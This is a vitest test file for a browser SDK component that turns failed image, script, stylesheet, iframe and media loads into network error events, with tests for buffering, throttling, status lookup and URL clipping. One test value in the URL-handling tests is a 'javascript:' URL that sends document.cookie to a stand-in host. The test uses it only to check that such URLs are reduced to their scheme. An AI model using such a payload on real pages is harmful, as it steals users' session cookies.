import type { NetworkEvent, NetworkStage } from '@bugsee/protocol';
import { describe, expect, it, vi } from 'vitest';
import {
  bufferEarlyResourceErrors,
  createResourceErrorSource,
  MAX_EARLY_RESOURCE_FAILURES,
  RESOURCE_ERROR_MAX_URLS,
  RESOURCE_ERROR_THROTTLE_MS,
  type ResourceErrorEnv,
} from './resource-error-source';

type Listener = (event: Event) => void;

function setup(opts: { performance?: ResourceErrorEnv['performance']; now?: () => number } = {}) {
  const added: Array<{ type: string; listener: Listener; options: unknown }> = [];
  const removed: Array<{ type: string; listener: Listener; options: unknown }> = [];
  const env: ResourceErrorEnv = {
    addEventListener: (type, listener, options) => added.push({ type, listener, options }),
    removeEventListener: (type, listener, options) => removed.push({ type, listener, options }),
    ...(opts.performance !== undefined ? { performance: opts.performance } : {}),
  };
  const source = createResourceErrorSource(env, { now: opts.now ?? (() => 1000) });
  const events: Array<[NetworkStage, NetworkEvent]> = [];
  const off = source.onAny((stage, event) => events.push([stage, event]));
  const fire = (target: unknown): void => added[0]?.listener({ target } as unknown as Event);
  return { added, removed, events, off, fire, source };
}

// A real element: the `src`/`href` PROPERTY is what the browser resolved; the ATTRIBUTE is what the page wrote.
const el = (tagName: string, props: Record<string, unknown> = {}) => ({
  nodeType: 1,
  tagName,
  getAttribute: (name: string) => {
    const v = props[name === 'href' ? 'href' : 'src'];
    return typeof v === 'string' ? v : null;
  },
  ...props,
});

describe('resource error source: failures from before the listener existed', () => {
  it('replays the held snapshots, in order, once, on activation, with their own time and detail', () => {
    const early = {
      take: vi.fn(() => [
        {
          kind: 'img',
          url: 'https://x.test/1.png',
          key: 'https://x.test/1.png',
          at: 11,
          status: 404,
        },
        {
          kind: 'video',
          url: 'https://x.test/2.mp4',
          key: 'https://x.test/2.mp4',
          at: 12,
          media: 'MediaError 4',
        },
      ]),
    };
    const events: Array<[NetworkStage, NetworkEvent]> = [];
    const source = createResourceErrorSource(
      { addEventListener: () => undefined, removeEventListener: () => undefined },
      { now: () => 999, early },
    );
    source.onAny((stage, event) => events.push([stage, event]));
    expect(early.take).toHaveBeenCalledTimes(1);
    expect(events.map(([s, e]) => [s, e.url, e.timestamp])).toEqual([
      ['before', 'https://x.test/1.png', 11],
      ['error', 'https://x.test/1.png', 11],
      ['before', 'https://x.test/2.mp4', 12],
      ['error', 'https://x.test/2.mp4', 12],
    ]);
    expect(events[1]?.[1]).toMatchObject({ status: 404, customError: 'img load failed' });
    expect(events[3]?.[1].custom).toEqual({ error: 'MediaError 4' });
  });

  it('the replay goes through the same throttle as live failures', () => {
    const early = {
      take: () => [
        { kind: 'img', url: 'https://x.test/1.png', key: 'https://x.test/1.png', at: 1 },
        { kind: 'img', url: 'https://x.test/1.png', key: 'https://x.test/1.png', at: 2 },
      ],
    };
    const events: Array<[NetworkStage, NetworkEvent]> = [];
    const source = createResourceErrorSource(
      { addEventListener: () => undefined, removeEventListener: () => undefined },
      { now: () => 3, early },
    );
    source.onAny((stage, event) => events.push([stage, event]));
    expect(events.filter(([s]) => s === 'error')).toHaveLength(1);
  });
});

describe('bufferEarlyResourceErrors', () => {
  function bufEnv(performance?: ResourceErrorEnv['performance']) {
    const listeners: Array<{ l: Listener; capture: unknown }> = [];
    const removed: unknown[] = [];
    const env = {
      addEventListener: (_t: string, l: Listener, capture?: boolean) => {
        listeners.push({ l, capture });
      },
      removeEventListener: (_t: string, l: Listener, capture?: boolean) => {
        removed.push([l, capture]);
      },
      ...(performance !== undefined ? { performance } : {}),
    };
    const fire = (target: unknown) => listeners[0]?.l({ target } as unknown as Event);
    return { env, listeners, removed, fire };
  }

  it('listens in the capture phase and snapshots the element AT THE MOMENT it failed', () => {
    const { env, listeners, fire } = bufEnv({ getEntriesByName: () => [{ responseStatus: 404 }] });
    const buffer = bufferEarlyResourceErrors(env, { now: () => 7 });
    expect(listeners).toHaveLength(1);
    expect(listeners[0]?.capture).toBe(true);
    const img: Record<string, unknown> = el('IMG', {
      src: 'https://x.test/broken.png',
      currentSrc: 'https://x.test/broken.png',
    });
    fire(img);
    img.src = 'https://x.test/fallback.png'; // an `onerror` fallback rewriting the element afterwards
    img.currentSrc = 'https://x.test/fallback.png';
    img.getAttribute = () => 'https://x.test/fallback.png';
    expect(buffer.take()).toEqual([
      {
        kind: 'img',
        url: 'https://x.test/broken.png',
        key: 'https://x.test/broken.png',
        at: 7,
        status: 404,
      },
    ]);
    expect(buffer.take()).toEqual([]);
  });

  it('keeps one failure per URL, skips what the source would skip, and is bounded', () => {
    const { env, fire } = bufEnv();
    const buffer = bufferEarlyResourceErrors(env);
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    fire(el('IMG', { getAttribute: () => '' }));
    fire(el('LINK', { rel: 'icon', href: 'https://x.test/i.ico' }));
    fire({ target: null });
    expect(buffer.take().map((f) => f.url)).toEqual(['https://x.test/a.png']);
    for (let i = 0; i < MAX_EARLY_RESOURCE_FAILURES + 5; i += 1) {
      fire(el('IMG', { src: `https://x.test/${i}.png` }));
    }
    const held = buffer.take();
    expect(held).toHaveLength(MAX_EARLY_RESOURCE_FAILURES);
    expect(held[0]?.url).toBe('https://x.test/0.png');
  });

  it('keeps the FIRST failure of a URL (its time), not the latest', () => {
    let t = 1;
    const { env, fire } = bufEnv();
    const buffer = bufferEarlyResourceErrors(env, { now: () => t });
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    t = 2;
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    expect(buffer.take().map((f) => f.at)).toEqual([1]);
  });

  it('a hostile element costs only itself', () => {
    const { env, fire } = bufEnv();
    const buffer = bufferEarlyResourceErrors(env);
    expect(() =>
      fire({
        nodeType: 1,
        get tagName(): string {
          throw new Error('hostile');
        },
      }),
    ).not.toThrow();
    fire(el('IMG', { src: 'https://x.test/ok.png' }));
    expect(buffer.take()).toHaveLength(1);
  });

  it('release removes the same capture listener, drops the backlog, and is idempotent', () => {
    const { env, listeners, removed, fire } = bufEnv();
    const buffer = bufferEarlyResourceErrors(env);
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    buffer.release();
    buffer.release();
    expect(removed).toEqual([[listeners[0]?.l, true]]);
    expect(buffer.take()).toEqual([]);
  });

  it('is inert without an event surface, and when attaching or detaching throws', () => {
    for (const env of [undefined, {}]) {
      const buffer = bufferEarlyResourceErrors(env);
      expect(buffer.take()).toEqual([]);
      buffer.release();
    }
    const throwing = bufferEarlyResourceErrors({
      addEventListener: () => {
        throw new Error('cross-origin');
      },
    });
    throwing.release(); // never attached: nothing to remove
    const detach = bufferEarlyResourceErrors({
      addEventListener: () => undefined,
      removeEventListener: () => {
        throw new Error('gone');
      },
    });
    expect(() => detach.release()).not.toThrow();
  });
});

describe('resource error source: activation', () => {
  it('listens for `error` in the CAPTURE phase on subscribe and removes the same listener on the last unsubscribe', () => {
    const { added, removed, off } = setup();
    expect(added).toHaveLength(1);
    expect(added[0]?.type).toBe('error');
    expect(added[0]?.options).toBe(true);
    expect(removed).toHaveLength(0);
    off();
    expect(removed).toHaveLength(1);
    expect(removed[0]).toEqual({ type: 'error', listener: added[0]?.listener, options: true });
  });

  it('does not listen without a subscriber', () => {
    const added: unknown[] = [];
    createResourceErrorSource({
      addEventListener: () => added.push(1),
      removeEventListener: () => undefined,
    });
    expect(added).toHaveLength(0);
  });
});

describe('resource error source: element kinds', () => {
  it.each([
    [
      'IMG',
      { currentSrc: 'https://x.test/a.png', src: 'https://x.test/a.png' },
      'img',
      'https://x.test/a.png',
    ],
    ['SCRIPT', { src: 'https://x.test/a.js' }, 'script', 'https://x.test/a.js'],
    ['LINK', { rel: 'stylesheet', href: 'https://x.test/a.css' }, 'link', 'https://x.test/a.css'],
    [
      'LINK',
      { rel: 'alternate stylesheet', href: 'https://x.test/alt.css' },
      'link',
      'https://x.test/alt.css',
    ],
    ['LINK', { rel: 'Preload', href: 'https://x.test/f.woff2' }, 'link', 'https://x.test/f.woff2'],
    ['LINK', { rel: 'modulepreload', href: 'https://x.test/m.js' }, 'link', 'https://x.test/m.js'],
    ['VIDEO', { currentSrc: 'https://x.test/v.mp4' }, 'video', 'https://x.test/v.mp4'],
    ['AUDIO', { src: 'https://x.test/a.mp3' }, 'audio', 'https://x.test/a.mp3'],
    ['SOURCE', { src: 'https://x.test/s.webm' }, 'source', 'https://x.test/s.webm'],
    ['IFRAME', { src: 'https://x.test/f.html' }, 'iframe', 'https://x.test/f.html'],
  ])('%s -> a failed network entry', (tag, props, kind, url) => {
    const { events, fire } = setup();
    fire(el(tag, props));
    expect(events.map(([stage]) => stage)).toEqual(['before', 'error']);
    const [before, error] = [events[0]?.[1], events[1]?.[1]] as [NetworkEvent, NetworkEvent];
    expect(before).toMatchObject({
      mechanism: 'fetch',
      method: 'GET',
      url,
      type: 'before',
      timestamp: 1000,
    });
    expect(error).toMatchObject({
      mechanism: 'fetch',
      method: 'GET',
      url,
      type: 'error',
      customError: `${kind} load failed`,
    });
    expect(error.id).toBe(before.id);
    expect(error.sequence).toBe(before.sequence);
    expect(error.status).toBeUndefined();
    expect(error.custom).toBeUndefined();
  });

  it('upper-cases a lower-case tag name (XHTML documents)', () => {
    const { events, fire } = setup();
    fire(el('img', { src: 'https://x.test/a.png' }));
    expect(events).toHaveLength(2);
  });

  it('upper-cases a lower-case <link> too (XHTML): its href attribute is the one read', () => {
    const { events, fire } = setup();
    fire(el('link', { rel: 'stylesheet', href: 'https://x.test/a.css' }));
    expect(events[1]?.[1].url).toBe('https://x.test/a.css');
  });

  it('prefers currentSrc, then src, then href; skips empty strings', () => {
    const { events, fire } = setup();
    fire(el('IMG', { currentSrc: '', src: 'https://x.test/b.png' }));
    fire(el('IMG', { currentSrc: 'https://x.test/c.png', src: 'https://x.test/other.png' }));
    expect(events.filter(([s]) => s === 'error').map(([, e]) => e.url)).toEqual([
      'https://x.test/b.png',
      'https://x.test/c.png',
    ]);
  });

  it.each([
    ['a non-loading <link> (icon)', el('LINK', { rel: 'icon', href: 'https://x.test/i.ico' })],
    ['a <link> without rel', el('LINK', { href: 'https://x.test/i.ico' })],
    ['a kind outside the list', el('DIV', { src: 'https://x.test/a' })],
    ['the window itself (no tagName)', { nodeType: undefined }],
    ['a non-element node', { nodeType: 3, tagName: 'IMG', src: 'https://x.test/a.png' }],
    ['a non-string tagName', { nodeType: 1, tagName: 5 }],
    ['null', null],
    ['a primitive', 'x'],
    ['an element with no URL at all', el('IMG')],
    ['an element with an empty src', el('IMG', { src: '' })],
  ])('ignores %s', (_name, target) => {
    const { events, fire } = setup();
    fire(target);
    expect(events).toEqual([]);
  });
});

describe('resource error source: empty src', () => {
  it.each([
    [
      'an img with src=""',
      el('IMG', { src: 'https://page.test/doc', currentSrc: '', getAttribute: () => '' }),
    ],
    [
      'a video reset with src=""',
      el('VIDEO', { src: 'https://page.test/doc', currentSrc: '', getAttribute: () => '  ' }),
    ],
    [
      'a link with no href attribute',
      el('LINK', { rel: 'stylesheet', href: 'https://page.test/doc', getAttribute: () => null }),
    ],
  ])('is not a failed load of the page itself: %s', (_name, target) => {
    const { events, fire } = setup();
    fire(target);
    expect(events).toEqual([]);
  });

  it('a media element that loaded and was then cleared (blank attribute, STALE currentSrc) is not a failure', () => {
    const { events, fire } = setup();
    fire(
      el('AUDIO', {
        src: 'https://page.test/doc',
        currentSrc: 'https://page.test/old-working.mp3',
        getAttribute: () => '',
      }),
    );
    expect(events).toEqual([]);
  });

  it('reports a <video> fed by <source> children (no src attribute, a real currentSrc)', () => {
    const { events, fire } = setup();
    fire(el('VIDEO', { currentSrc: 'https://page.test/v.mp4', getAttribute: () => null }));
    expect(events[1]?.[1].url).toBe('https://page.test/v.mp4');
  });

  it('an element without getAttribute (a minimal host) falls back to its properties', () => {
    const { events, fire } = setup();
    fire({ nodeType: 1, tagName: 'IMG', src: 'https://page.test/a.png' });
    expect(events[1]?.[1].url).toBe('https://page.test/a.png');
  });

  it('an attribute with no resolved address at all (properties empty) is skipped', () => {
    const { events, fire } = setup();
    fire(el('IMG', { getAttribute: () => 'x.png', src: '', currentSrc: '' }));
    expect(events).toEqual([]);
  });

  it('still reports an element with a real attribute, using the resolved property', () => {
    const { events, fire } = setup();
    fire(el('IMG', { src: 'https://page.test/rel.png', getAttribute: () => 'rel.png' }));
    expect(events[1]?.[1].url).toBe('https://page.test/rel.png');
  });
});

describe('resource error source: URL handling', () => {
  it('passes the URL raw (the network provider owns redaction) but never a data: payload', () => {
    const { events, fire } = setup();
    fire(el('IMG', { src: `data:image/png;base64,${'A'.repeat(5000)}` }));
    expect(events[1]?.[1].url).toBe('data:image/png;base64,');
  });

  it('keeps a blob: URL whole (an origin and an id carry no payload), however long the origin', () => {
    const { events, fire } = setup();
    const blob = `blob:https://www.a-rather-long-example-origin.test/${'0123456789abcdef'.repeat(3)}`;
    fire(el('IMG', { src: blob }));
    expect(events[1]?.[1].url).toBe(blob);
  });

  it('bounds a data: header that is itself long (parameters) even when it ends in a comma', () => {
    const { events, fire } = setup();
    fire(el('IMG', { src: `data:image/svg+xml;name=${'n'.repeat(200)};base64,PAYLOAD` }));
    const url = events[1]?.[1].url as string;
    expect(url).toHaveLength(64);
    expect(url).not.toContain('PAYLOAD');
  });

  it('reduces javascript: URLs to their scheme, and bounds a data: URL with no comma', () => {
    const { events, fire } = setup();
    fire(el('IMG', { src: 'blob:https://x.test/uuid-1' }));
    fire(el('IMG', { src: `data:${'x'.repeat(500)}` }));
    fire(el('IFRAME', { src: 'javascript:fetch("//x?"+document.cookie),secret' }));
    const urls = events.filter(([s]) => s === 'error').map(([, e]) => e.url);
    expect(urls[0]).toBe('blob:https://x.test/uuid-1');
    expect(urls[1]).toHaveLength(64);
    expect(urls[2]).toBe('javascript:');
  });

  it('looks the status up and throttles by the FULL address; only the reported URL is clipped', () => {
    const lookups: string[] = [];
    const performance = {
      getEntriesByName: (name: string) => {
        lookups.push(name);
        return [{ responseStatus: 404 }];
      },
    };
    const { events, fire } = setup({ performance });
    const base = `https://x.test/${'a'.repeat(2100)}`;
    fire(el('IMG', { src: `${base}1.png` }));
    fire(el('IMG', { src: `${base}2.png` })); // shares the first 2048 characters: a DISTINCT failure
    expect(lookups).toEqual([`${base}1.png`, `${base}2.png`]);
    const errors = events.filter(([s]) => s === 'error').map(([, e]) => e);
    expect(errors).toHaveLength(2);
    expect(errors.every((e) => e.url.length === 2048 && e.status === 404)).toBe(true);
  });

  it('bounds a pathological http URL', () => {
    const { events, fire } = setup();
    fire(el('IMG', { src: `https://x.test/${'a'.repeat(5000)}` }));
    expect(events[1]?.[1].url).toHaveLength(2048);
  });
});

describe('resource error source: status (PerformanceResourceTiming.responseStatus)', () => {
  const perfOf = (entries: unknown[]) => ({
    getEntriesByName: vi.fn(() => entries),
  });

  it('keeps a 400 status (the boundary)', () => {
    const { events, fire } = setup({ performance: perfOf([{ responseStatus: 400 }]) });
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    expect(events[1]?.[1].status).toBe(400);
  });

  it('reads the status of the LAST matching resource entry for the element URL', () => {
    const performance = perfOf([{ responseStatus: 200 }, { responseStatus: 404 }]);
    const { events, fire } = setup({ performance });
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    expect(performance.getEntriesByName).toHaveBeenCalledWith('https://x.test/a.png', 'resource');
    expect(events[1]?.[1].status).toBe(404);
  });

  it.each([
    ['no performance object', undefined],
    ['no entry', perfOf([])],
    [
      'a success status (undecodable image, failed module import)',
      perfOf([{ responseStatus: 200 }]),
    ],
    ['a 399 status', perfOf([{ responseStatus: 399 }])],
    ['a 0 status (cross-origin without Timing-Allow-Origin)', perfOf([{ responseStatus: 0 }])],
    ['an engine without the field (Safari)', perfOf([{}])],
    ['a non-number status', perfOf([{ responseStatus: '404' }])],
    [
      'a throwing lookup',
      {
        getEntriesByName: () => {
          throw new Error('boom');
        },
      },
    ],
  ])('omits status for %s', (_name, performance) => {
    const { events, fire } = setup(performance === undefined ? {} : { performance });
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    expect(events).toHaveLength(2);
    expect(events[1]?.[1]).not.toHaveProperty('status');
  });
});

describe('resource error source: media errors', () => {
  it('records MediaError code and message from the media element', () => {
    const { events, fire } = setup();
    fire(
      el('VIDEO', {
        currentSrc: 'https://x.test/v.mp4',
        error: { code: 4, message: 'DEMUXER_ERROR_COULD_NOT_OPEN' },
      }),
    );
    expect(events[1]?.[1].custom).toEqual({ error: 'MediaError 4: DEMUXER_ERROR_COULD_NOT_OPEN' });
  });

  it('omits the message when empty or absent', () => {
    const { events, fire } = setup();
    fire(el('AUDIO', { src: 'https://x.test/a.mp3', error: { code: 3, message: '' } }));
    fire(el('AUDIO', { src: 'https://x.test/b.mp3', error: { code: 2 } }));
    const errors = events.filter(([s]) => s === 'error').map(([, e]) => e.custom?.error);
    expect(errors).toEqual(['MediaError 3', 'MediaError 2']);
  });

  it.each([
    ['null error', el('VIDEO', { src: 'https://x.test/v', error: null })],
    ['non-numeric code', el('VIDEO', { src: 'https://x.test/v', error: { code: 'x' } })],
    [
      'a <source> (its parent carries no error)',
      el('SOURCE', { src: 'https://x.test/v', parentElement: { error: { code: 4 } } }),
    ],
    ['a non-media element', el('IMG', { src: 'https://x.test/v' })],
  ])('has no media detail for %s', (_name, target) => {
    const { events, fire } = setup();
    fire(target);
    expect(events[1]?.[1].custom).toBeUndefined();
  });
});

describe('resource error source: throttle', () => {
  it('collapses repeats of one URL inside the window, per URL', () => {
    let t = 0;
    const { events, fire } = setup({ now: () => t });
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    fire(el('IMG', { src: 'https://x.test/b.png' }));
    t = RESOURCE_ERROR_THROTTLE_MS - 1;
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    expect(events.filter(([s]) => s === 'error')).toHaveLength(2);
  });

  it('reports the URL again once the window has passed, and the window restarts from that report', () => {
    let t = 0;
    const { events, fire } = setup({ now: () => t });
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    t = RESOURCE_ERROR_THROTTLE_MS;
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    expect(events.filter(([s]) => s === 'error')).toHaveLength(2); // exactly at the boundary: reported
    t += 1;
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    expect(events.filter(([s]) => s === 'error')).toHaveLength(2);
  });

  it('a throttled repeat does not consume an id', () => {
    const { events, fire } = setup();
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    fire(el('IMG', { src: 'https://x.test/a.png' }));
    fire(el('IMG', { src: 'https://x.test/b.png' }));
    expect(events.filter(([s]) => s === 'error').map(([, e]) => e.id)).toEqual(['r1', 'r2']);
  });

  it('remembers at most RESOURCE_ERROR_MAX_URLS URLs, forgetting the oldest first', () => {
    const { events, fire } = setup();
    for (let i = 0; i <= RESOURCE_ERROR_MAX_URLS; i += 1) {
      fire(el('IMG', { src: `https://x.test/${i}.png` }));
    }
    const before = events.length;
    fire(el('IMG', { src: 'https://x.test/1.png' })); // still remembered: throttled
    expect(events.length).toBe(before);
    fire(el('IMG', { src: 'https://x.test/0.png' })); // evicted: reported again
    expect(events.length).toBe(before + 2);
  });

  it('a re-reported URL moves to the newest end of the eviction order', () => {
    let t = 0;
    const { events, fire } = setup({ now: () => t });
    for (let i = 0; i < RESOURCE_ERROR_MAX_URLS; i += 1) {
      fire(el('IMG', { src: `https://x.test/${i}.png` }));
    }
    t = RESOURCE_ERROR_THROTTLE_MS;
    fire(el('IMG', { src: 'https://x.test/0.png' })); // reported again: now the newest
    fire(el('IMG', { src: `https://x.test/${RESOURCE_ERROR_MAX_URLS}.png` })); // overflow evicts 1, not 0
    const before = events.length;
    t += 1;
    fire(el('IMG', { src: 'https://x.test/0.png' }));
    expect(events.length).toBe(before); // 0 is still remembered
  });

  it('forgets the throttle on deactivation', () => {
    const { added, off, source, events } = setup();
    added[0]?.listener({ target: el('IMG', { src: 'https://x.test/a.png' }) } as unknown as Event);
    off();
    source.onAny((s, e) => events.push([s, e]));
    expect(added).toHaveLength(2);
    added[1]?.listener({ target: el('IMG', { src: 'https://x.test/a.png' }) } as unknown as Event);
    expect(events.filter(([s]) => s === 'error')).toHaveLength(2);
  });
});

describe('resource error source: containment', () => {
  it('never throws into the page when an element getter throws', () => {
    const { events, fire } = setup();
    const hostile = {
      nodeType: 1,
      get tagName(): string {
        throw new Error('hostile');
      },
    };
    expect(() => fire(hostile)).not.toThrow();
    expect(events).toEqual([]);
  });
});
